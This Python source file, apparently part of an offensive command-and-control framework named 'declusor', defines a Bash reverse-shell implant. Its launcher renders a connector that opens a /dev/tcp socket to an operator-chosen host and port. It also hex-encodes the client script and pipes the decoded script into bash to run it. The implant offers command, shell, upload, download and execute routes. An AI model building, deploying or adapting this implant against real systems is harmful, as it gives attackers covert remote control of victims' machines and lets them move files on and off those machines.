"""POSIX shell client implant extension, runtime adapter, and asset processor."""

from collections.abc import Mapping
from pathlib import Path
from typing import Final

from declusor import config, contract, core, util

from .connection import ShellSocketConnection
from .renderer import ShellSocketRenderer

_DEFAULT_ROOT = Path(__file__).resolve().parents[2]


class ShellSocketConfig(contract.ParsedArguments, total=False):
    """Client-specific configuration options for shell_socket."""


class ShellSocketImplant(contract.IImplantExtension[ShellSocketConfig]):
    """Implant that configures the POSIX/Bash reverse-shell client.

    Deploys a Bash payload that operates over bidirectional file descriptor 3,
    receiving its transport attachment snippet dynamically from the active
    ``ITransportRuntime`` (e.g. ``/dev/tcp`` for plain TCP).
    """

    name = "shell_socket"
    """Unique implant identifier."""

    description = "Bash-based reverse shell implant operating over FD 3."
    """Human-readable implant description."""

    version = "1.0.0"
    """SemVer version string."""

    author = "github.com/othonhugo"
    """Author identifier."""

    target_runtime = config.TargetRuntime.POSIX_SH.value
    """Target runtime environment identifier for M x N transport composition."""

    options_type = ShellSocketConfig
    """Parsed options schema type."""

    routes = {
        config.OfficialRoute.LOAD.value: core.OFFICIAL_ROUTES[config.OfficialRoute.LOAD.value],
        config.OfficialRoute.COMMAND.value: core.OFFICIAL_ROUTES[config.OfficialRoute.COMMAND.value],
        config.OfficialRoute.SHELL.value: core.OFFICIAL_ROUTES[config.OfficialRoute.SHELL.value],
        config.OfficialRoute.UPLOAD.value: core.OFFICIAL_ROUTES[config.OfficialRoute.UPLOAD.value],
        config.OfficialRoute.DOWNLOAD.value: core.OFFICIAL_ROUTES[config.OfficialRoute.DOWNLOAD.value],
        config.OfficialRoute.EXECUTE.value: core.OFFICIAL_ROUTES[config.OfficialRoute.EXECUTE.value],
        config.OfficialRoute.INFO.value: core.OFFICIAL_ROUTES[config.OfficialRoute.INFO.value],
    }
    """Supported route table mappings."""

    supported_launcher_kinds: frozenset[config.LauncherKind] = frozenset(
        {
            config.LauncherKind.STAGED,
            config.LauncherKind.STAGELESS,
        }
    )
    """Set of supported launcher delivery kinds."""

    @classmethod
    def configure_parser(cls, parser: contract.IArgumentParser, /) -> None:
        """Register shell_socket-specific command-line arguments."""

        return None

    @classmethod
    def extract_options(cls, raw: Mapping[str, object], /) -> ShellSocketConfig:
        """Extract and construct typed options for shell_socket."""

        return ShellSocketConfig()

    @classmethod
    def build_config(
        cls,
        host: str,
        port: int,
        options: ShellSocketConfig,
        /,
        filesystem: contract.ImplantFilesystem | None = None,
        mode: config.ExecutionMode = config.DEFAULT_EXECUTION_MODE,
    ) -> contract.ImplantConfig[ShellSocketConfig]:
        """Build the shell_socket client configuration."""

        resolved_filesystem = filesystem or contract.ImplantFilesystem.from_root(_DEFAULT_ROOT)

        return contract.ImplantConfig(
            kind=cls.name,
            host=host,
            port=port,
            options=options,
            options_type=cls.options_type,
            filesystem=resolved_filesystem,
            mode=mode,
        )

    @classmethod
    def validate(cls, implant_config: contract.ImplantConfig[ShellSocketConfig], /) -> None:
        """Validate the shell_socket client configuration."""

        core.validate_implant_launchers(
            implant_config,
            client_filename="shell_socket_client.sh",
            stager_filename="shell_socket_stager.sh",
        )

    @classmethod
    def build_runtime(
        cls,
        implant_config: contract.ImplantConfig[ShellSocketConfig],
        /,
        *,
        client_connector: str = "",
    ) -> contract.IImplantRuntime:
        """Build the shell_socket runtime from implant configuration and transport connector."""

        return ShellSocketRuntime(implant_config, client_connector=client_connector)


class ShellSocketRuntime(contract.IImplantRuntime):
    """Runtime adapter between shell_socket configuration and accepted transports."""

    DEFAULT_WRAPPER_TEMPLATE: Final[str] = (
        """bash -c 'printf "%s" "$1" | while IFS= read -r -n2 byte; do printf "%b" "\\\\x$byte"; done | bash' _ '$DECLUSOR_SCRIPT'"""
    )
    """Default shell invocation template for monolithic stageless launcher."""

    STAGED_WRAPPER_TEMPLATE: Final[str] = "bash -c '$DECLUSOR_SCRIPT'"
    """Shell invocation template for lightweight staged loader."""

    def __init__(
        self,
        implant_config: contract.ImplantConfig[ShellSocketConfig],
        /,
        *,
        client_connector: str = "",
    ) -> None:
        """Initialize shell implant runtime with active configuration, renderer, and processor."""

        self._implant_config = implant_config
        self._client_connector = client_connector
        self._renderer = ShellSocketRenderer()
        self._processor = ShellSocketProcessor(implant_config.filesystem)

    @property
    def processor(self) -> contract.IImplantProcessor:
        """The shell_socket file store."""

        return self._processor

    @property
    def launcher(self) -> contract.LauncherDelivery:
        """Return the rendered shell client launcher delivery envelope."""

        kind = self._implant_config.launcher_kind
        rendered_bytes = self._processor.render_launcher(
            self._implant_config.host,
            self._implant_config.port,
            kind=kind,
            client_connector=self._client_connector,
        )

        wrapper = self.STAGED_WRAPPER_TEMPLATE if kind is config.LauncherKind.STAGED else self.DEFAULT_WRAPPER_TEMPLATE

        return contract.LauncherDelivery(
            script=rendered_bytes,
            wrapper_template=wrapper,
            kind=kind,
        )

    def create_connection(self, transport: contract.ITransport, /) -> contract.IConnection:
        """Create a shell_socket connection for an accepted transport channel."""

        stage1_payload: bytes | None = None
        if self._implant_config.launcher_kind is config.LauncherKind.STAGED:
            stageless_bytes = self._processor.render_launcher(
                self._implant_config.host,
                self._implant_config.port,
                kind=config.LauncherKind.STAGELESS,
                client_connector=self._client_connector,
            )
            stage1_payload = core.decode_staged_payload(stageless_bytes)

        return ShellSocketConnection(
            transport,
            self._renderer,
            self._processor,
            timeout=self._implant_config.timeout or config.DEFAULT_CONNECTION_TIMEOUT,
            stage1_payload=stage1_payload,
        )


class ShellSocketProcessor(core.AssetProcessor):
    """Filesystem adapter for shell implant templates, libraries and payloads."""

    def __init__(
        self,
        filesystem: contract.ImplantFilesystem,
        library_extensions: tuple[str, ...] = (".sh",),
        module_extensions: tuple[str, ...] = (".sh",),
    ) -> None:
        """Initialize asset processor with filesystem paths and permitted extensions."""

        super().__init__(
            filesystem,
            library_extensions=library_extensions,
            module_extensions=module_extensions,
            library_separator=b"\n",
        )

    def render_launcher(
        self,
        host: str,
        port: int,
        /,
        *,
        acknowledge: bytes = b"",
        kind: config.LauncherKind = config.LauncherKind.STAGELESS,
        client_connector: str = "",
    ) -> bytes:
        """Read, interpolate, and render the client launcher script."""

        del acknowledge
        connector = client_connector.strip() if client_connector else f'exec 3<>"/dev/tcp/{host}/{port}" || exit 1'

        if kind is config.LauncherKind.STAGED:
            stager_path = self._filesystem.launchers / "shell_socket_stager.sh"

            try:
                stager_template = stager_path.read_text(encoding="utf-8")
            except OSError as error:
                raise config.ConnectionError(f"Failed to read stager script: {error}") from error

            with_connector = stager_template.replace(": # DECLUSOR_TRANSPORT_CONNECTOR", connector).replace(
                "# DECLUSOR_TRANSPORT_CONNECTOR",
                connector,
            )
            rendered = util.format_template(
                with_connector,
                HOST=host,
                PORT=str(port),
                DECLUSOR_HOST=host,
                DECLUSOR_PORT=str(port),
                DECLUSOR_TRANSPORT_CONNECTOR=connector,
            )

            return rendered.strip().encode("utf-8")

        launcher_path = self._filesystem.launchers / "shell_socket_client.sh"

        try:
            client_script_template = launcher_path.read_text(encoding="utf-8")
        except OSError as error:
            raise config.ConnectionError(f"Failed to read client script: {error}") from error

        with_connector = client_script_template.replace(": # DECLUSOR_TRANSPORT_CONNECTOR", connector).replace(
            "# DECLUSOR_TRANSPORT_CONNECTOR",
            connector,
        )
        rendered = util.format_template(
            with_connector,
            DECLUSOR_HOST=host,
            DECLUSOR_PORT=str(port),
            DECLUSOR_TRANSPORT_CONNECTOR=connector,
        )

        encoded = rendered.strip().encode("utf-8").hex()

        return encoded.encode("ascii")
